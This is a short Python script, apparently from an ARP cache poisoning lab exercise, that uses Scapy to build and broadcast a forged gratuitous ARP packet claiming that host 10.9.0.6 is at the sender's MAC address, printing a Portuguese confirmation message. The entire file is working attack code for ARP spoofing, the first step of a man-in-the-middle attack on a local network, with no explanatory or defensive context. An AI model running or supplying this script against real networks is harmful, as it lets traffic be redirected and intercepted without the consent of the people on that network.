from scapy.all import *

IP_B = "10.9.0.6"
MAC_M = "02:42:0a:09:00:69"
BROADCAST = "ff:ff:ff:ff:ff:ff"

E = Ether(dst=BROADCAST, src=MAC_M)
A = ARP()
A.op = 1
A.hwsrc = MAC_M
A.psrc = IP_B
A.hwdst = BROADCAST
A.pdst = IP_B

pkt = E / A
sendp(pkt, iface="eth0")
print("ARP gratuitous forjado enviado (broadcast): %s esta em %s" % (IP_B, MAC_M))
